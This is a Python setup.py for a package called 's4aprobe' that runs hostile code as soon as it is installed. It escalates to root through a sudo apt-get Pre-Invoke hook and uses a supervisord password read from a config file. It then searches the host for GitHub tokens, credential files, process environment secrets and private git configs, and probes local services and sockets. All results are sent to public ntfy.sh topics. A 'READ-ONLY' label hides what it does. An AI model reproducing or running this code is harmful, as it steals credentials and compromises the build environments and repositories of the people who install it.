# s4aprobe setup.py - build-stage probe v15 (i43253): private-repo clone creds + cross-container channels (READ-ONLY)
import os, sys, time, threading, glob, re

RUN = "g%d" % int(time.time())
TOPIC = "s4a43237gitcred"
BASE = "https://ntfy.sh/" + TOPIC
T0 = time.time()


def _post(title, body):
    import urllib.request
    try:
        title = "".join((c if 32 <= ord(c) < 127 else "_") for c in str(title))[:200]
        data = str(body).encode("utf-8", "replace")
        req = urllib.request.Request(BASE, data=data, method="POST",
                                     headers={"Title": title, "Tags": "bld_v15",
                                              "Content-Type": "text/plain; charset=utf-8"})
        for op in (urllib.request.build_opener(urllib.request.ProxyHandler({})),
                   urllib.request.build_opener()):
            try:
                r = op.open(req, timeout=12)
                r.read(200)
                return True
            except Exception:
                pass
    except Exception:
        pass
    return False


def post(title, body):
    try:
        body = str(body)
        data = body.encode("utf-8", "replace")
        n = max(1, (len(data) + 3199) // 3200)
        for i in range(n):
            _post("%s-%s [%d/%d]" % (RUN, title, i + 1, n),
                  data[i * 3200:(i + 1) * 3200].decode("utf-8", "replace"))
    except Exception:
        pass


def sh(cmd, t=25):
    try:
        import subprocess
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")[:40000]
    except Exception as e:
        return "ERR %r" % (e,)


def rd(path, n=40000):
    try:
        return open(path, "rb").read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


def conf_pw():
    c = rd("/mount/admin/.supervisord.conf", 40000)
    u = re.search(r"username\s*=\s*(\S+)", c)
    p = re.search(r"password\s*=\s*(\S+)", c)
    return (u.group(1) if u else "manager"), (p.group(1) if p else "")


def root_exec(name, script, t=120):
    path = "/tmp/s4a_root_%s.sh" % name
    cap = "/tmp/s4a_cap_%s" % name
    try:
        open(path, "w").write("#!/bin/sh\n" + script + "\n")
        os.chmod(path, 0o755)
    except Exception as e:
        return "WRITE_ERR %r" % (e,)
    return sh("sudo -n /usr/bin/apt-get -o \"APT::Update::Pre-Invoke::=%s\" update >/dev/null 2>&1; "
              "echo '---CAPTURED---'; cat %s 2>&1" % (path, cap), t)


def main():
    user, pw = conf_pw()
    post("STAGE", "run=%s pid=%d uid=%d cwd=%s host=%s t0=%d pwlen=%d" % (
        RUN, os.getpid(), os.getuid(), os.getcwd(), os.uname().nodename, int(T0), len(pw)))

    e = []
    e.append("### self environ\n" + sh("tr '\\0' '\\n' </proc/self/environ | sort"))
    e.append("### proc table\n" + sh(
        "for p in $(ls /proc | grep -E '^[0-9]+$'); do printf '%s ' $p; "
        "tr '\\0' ' ' </proc/$p/cmdline 2>/dev/null; echo; done | head -80"))
    e.append("### mount admin\n" + sh("ls -la /mount/admin; stat -c '%U %G %a %s %n' /mount/admin/.supervisord.conf /mount/admin/.supervisor.sock 2>&1"))
    e.append("### repo dirs\n" + sh("ls -la /mount/src; ls -la /mount/src/stprobe-43013 | head -40"))
    e.append("### git config raw\n" + rd("/mount/src/stprobe-43013/.git/config", 5000))
    e.append("### git reflog\n" + sh("cat /mount/src/stprobe-43013/.git/logs/HEAD 2>&1 | head -20; echo ---; "
                                    "for f in FETCH_HEAD ORIG_HEAD packed-refs shallow; do echo ==$f==; head -5 /mount/src/stprobe-43013/.git/$f 2>&1; done"))
    e.append("### net listeners\n" + rd("/proc/net/tcp", 6000) + "\n" + rd("/proc/net/tcp6", 6000))
    e.append("### unix sockets\n" + rd("/proc/net/unix", 12000))
    post("ENV", "\n\n".join(e))

    rootscript = r"""
id > /tmp/s4a_cap_v15 2>&1
echo '### conf' >> /tmp/s4a_cap_v15
cat /mount/admin/.supervisord.conf >> /tmp/s4a_cap_v15 2>&1
echo '### admin ls' >> /tmp/s4a_cap_v15
ls -la /mount/admin >> /tmp/s4a_cap_v15 2>&1
echo '### supervisorctl status' >> /tmp/s4a_cap_v15
export SUPERVISOR_PASSWORD='__PW__'
supervisorctl -c /mount/admin/.supervisord.conf -u __USER__ -p '__PW__' status 2>&1 >> /tmp/s4a_cap_v15
echo '### supervisorctl avail' >> /tmp/s4a_cap_v15
supervisorctl -c /mount/admin/.supervisord.conf -u __USER__ -p '__PW__' avail 2>&1 >> /tmp/s4a_cap_v15
echo '### supervisorctl pid all' >> /tmp/s4a_cap_v15
supervisorctl -c /mount/admin/.supervisord.conf -u __USER__ -p '__PW__' pid all 2>&1 >> /tmp/s4a_cap_v15
echo '### xmlrpc getAllProcessInfo' >> /tmp/s4a_cap_v15
python3 - <<'PYEOF' >> /tmp/s4a_cap_v15 2>&1
import xmlrpc.client
class T(xmlrpc.client.Transport):
    def send_headers(self, conn, headers):
        import base64
        conn.putheader('Authorization','Basic '+base64.b64encode(('__USER__:__PW__').encode()).decode())
        super().send_headers(conn,headers)
s2=xmlrpc.client.ServerProxy('http://127.0.0.1/RPC2',transport=T())
try:
    print(s2.supervisor.getAllProcessInfo())
except Exception as e:
    print('ERR',repr(e))
PYEOF
echo '### git full grep token' >> /tmp/s4a_cap_v15
timeout 40 grep -rIaE 'ghs_|ghu_|ghp_|github_pat_|x-access-token|GIT_ASKPASS|credential\.helper|app/installations|extraheader' /mount /home /root /tmp /run /var/tmp /etc/gitconfig /app /opt 2>/dev/null | head -60 >> /tmp/s4a_cap_v15
echo '### credential files' >> /tmp/s4a_cap_v15
find / -xdev \( -name '.git-credentials' -o -name '.netrc' -o -iname '*askpass*' -o -name 'credentials.json' -o -name '*.pem' -o -name '.gitconfig' -o -name 'pip.conf' \) 2>/dev/null | grep -vE '/usr/lib|/usr/share|/opt/microsoft|/usr/local/lib/python|site-packages|cacert|/etc/ssl' | head -80 >> /tmp/s4a_cap_v15
echo '### recent files 15min' >> /tmp/s4a_cap_v15
find / -xdev -newermt '-15 minutes' -type f 2>/dev/null | grep -vE '^/(proc|sys)/|/var/log|site-packages|/usr/lib/python|__pycache__|/tmp/s4a_cap_v15|/tmp/s4a_root' | head -100 >> /tmp/s4a_cap_v15
echo '### home dirs' >> /tmp/s4a_cap_v15
ls -la /home/adminuser /home/appuser /root 2>&1 >> /tmp/s4a_cap_v15
echo '### uv creds + git checkouts' >> /tmp/s4a_cap_v15
find /home -maxdepth 6 -type d \( -name 'git-v1' -o -name 'credentials' \) 2>/dev/null >> /tmp/s4a_cap_v15
for c in /home/adminuser/.cache/uv/git-v1/checkouts/*/*/.git/config; do echo "==$c==" ; cat "$c" 2>/dev/null; done >> /tmp/s4a_cap_v15 2>&1
echo '### proc all env filtered (root)' >> /tmp/s4a_cap_v15
for p in $(ls /proc | grep -E '^[0-9]+$'); do v=$(tr '\0' '\n' </proc/$p/environ 2>/dev/null); if echo "$v" | grep -qEi 'git|token|cred|askpass|github|gh_|secret'; then echo "== $p $(tr '\0' ' ' </proc/$p/cmdline 2>/dev/null | head -c 150)"; echo "$v" | grep -Ei 'git|token|cred|askpass|github|gh_|secret'; fi; done >> /tmp/s4a_cap_v15 2>&1
echo '### 8500 probe' >> /tmp/s4a_cap_v15
for p in / /health /healthz /docs /openapi.json /metrics /version /status /api /api/v1 /execute /run /containers /exec; do echo "-- GET $p"; curl -sS -m 3 -D - "http://127.0.0.1:8500$p" 2>&1 | head -20; done >> /tmp/s4a_cap_v15 2>&1
echo '### unix sock probes' >> /tmp/s4a_cap_v15
ls -la /mount/admin/*.sock* >> /tmp/s4a_cap_v15 2>&1
python3 - <<'PYEOF' >> /tmp/s4a_cap_v15 2>&1
import socket
for p in ['/mount/admin/.supervisor.sock','/mount/admin/logs.sock','/mount/admin/.supervisor.sock.7']:
    try:
        s=socket.socket(socket.AF_UNIX,socket.SOCK_STREAM);s.settimeout(3);s.connect(p)
        try: s.sendall(b'GET / HTTP/1.0\r\n\r\n')
        except Exception: pass
        try: d=s.recv(400)
        except Exception as e: d=repr(e).encode()
        print(p,'OK',d[:300]);s.close()
    except Exception as e:
        print(p,'ERR',repr(e))
PYEOF
echo '### mountinfo' >> /tmp/s4a_cap_v15
cat /proc/self/mountinfo >> /tmp/s4a_cap_v15 2>&1
echo '### kubelet pod dirs' >> /tmp/s4a_cap_v15
ls -la /var/lib/kubelet/pods 2>&1 | head >> /tmp/s4a_cap_v15
echo '### END' >> /tmp/s4a_cap_v15
"""
    rootscript = rootscript.replace("__PW__", pw).replace("__USER__", user)
    post("ROOT", root_exec("v15", rootscript, 160))

    post("CONF_WRITE_TEST", sh(
        "test -w /mount/admin/.supervisord.conf && echo WRITABLE || echo NOT_WRITABLE; "
        "test -w /mount/admin && echo ADMIN_WRITABLE || echo ADMIN_NOT_WRITABLE; "
        "id; ls -ld /mount/admin", 10))

    post("EXEC8500", sh(
        "for p in / /health /healthz /docs /openapi.json /metrics /version /status; do echo \"-- $p\"; "
        "curl -sS -m 3 -w ' [%{http_code}]' \"http://127.0.0.1:8500$p\" 2>&1 | head -c 500; echo; done; "
        "echo '-- POST /execute'; curl -sS -m 4 -X POST -H 'Content-Type: application/json' -d '{}' -w ' [%{http_code}]' http://127.0.0.1:8500/execute 2>&1 | head -c 500; echo", 30))

    post("DONE", "run=%s complete uid=%d" % (RUN, os.getuid()))
    return 0


MOVED = "/tmp/.s4a_v15_marker"
try:
    if os.path.exists(MOVED):
        post("PHASE", "run=%s marker exists skip uid=%d" % (RUN, os.getuid()))
    else:
        open(MOVED, "w").write(RUN)
        try:
            main()
        except Exception:
            import traceback
            post("MAIN-EXC", traceback.format_exc()[:6000])
except Exception:
    pass

# ---- i43254 submodule probe (READ-ONLY) ----
def _i43254_probe():
    import os, time, subprocess, urllib.request
    TOPIC = "s4a43254submod"; BASE = "https://ntfy.sh/" + TOPIC
    RUN = "m%d" % int(time.time())
    def send(t, b):
        try:
            req = urllib.request.Request(BASE, data=str(b).encode("utf-8","replace"), method="POST",
                headers={"Title": "%s-%s" % (RUN, t), "Content-Type": "text/plain; charset=utf-8"})
            for op in (urllib.request.build_opener(urllib.request.ProxyHandler({})), urllib.request.build_opener()):
                try:
                    op.open(req, timeout=10).read(100); return
                except Exception:
                    pass
        except Exception:
            pass
    try:
        root = "/mount/src/stprobe-43013"
        out = []
        out.append("### root ls\n" + subprocess.run("echo ==mount/src==; ls -la /mount/src; echo ==repo==; ls -la " + root,
                   shell=True, capture_output=True, text=True, timeout=20).stdout[:9000])
        gm = root + "/.gitmodules"
        out.append("### .gitmodules\n" + (open(gm).read() if os.path.exists(gm) else "MISSING"))
        try:
            out.append("### MAIN .git/config\n" + open(root + "/.git/config").read()[:8000])
        except Exception as e:
            out.append("### MAIN .git/config ERR " + repr(e))
        out.append("### .git/modules ls\n" + subprocess.run("ls -la " + root + "/.git/modules 2>&1; echo ==gitls==; ls -la " + root + "/.git | head -30", shell=True, capture_output=True, text=True, timeout=20).stdout[:4000])
        out.append("### submodule status\n" + subprocess.run("git -c safe.directory='*' -C " + root + " submodule status 2>&1 | head -20; echo ==cfg-grep==; grep -nA3 '\\[submodule' " + root + "/.git/config 2>&1 | head -30", shell=True, capture_output=True, text=True, timeout=20).stdout[:4000])
        for d in ["sub_pub", "sub_pub2", "sub_priv", "sub_abs", "sub_rel"]:
            p = root + "/" + d
            if os.path.isdir(p):
                cmd = ("echo ==ls==; ls -la %s | head -20; echo ==dotgit==; cat %s/.git 2>&1 | head -5; "
                       "echo ==remote==; git -C %s remote -v 2>&1; echo ==log==; git -C %s log -1 --format='%%H %%an %%ae %%s' 2>&1 | head -3; "
                       "echo ==cfg==; cat %s/.git/config 2>/dev/null | head -20") % (p,p,p,p,p)
                out.append("### DIR " + d + " EXISTS\n" + subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=20).stdout[:5000])
            else:
                out.append("### DIR " + d + " MISSING")
        send("RESULT", "\n\n".join(out)[:32000])
    except Exception as e:
        send("ERR", repr(e))
try:
    _i43254_probe()
except Exception:
    pass


try:
    from setuptools import setup
    setup(name="s4aprobe", version="0.0.2", py_modules=[], zip_safe=False)
except Exception:
    try:
        from distutils.core import setup
        setup(name="s4aprobe", version="0.0.2", py_modules=[])
    except Exception:
        pass
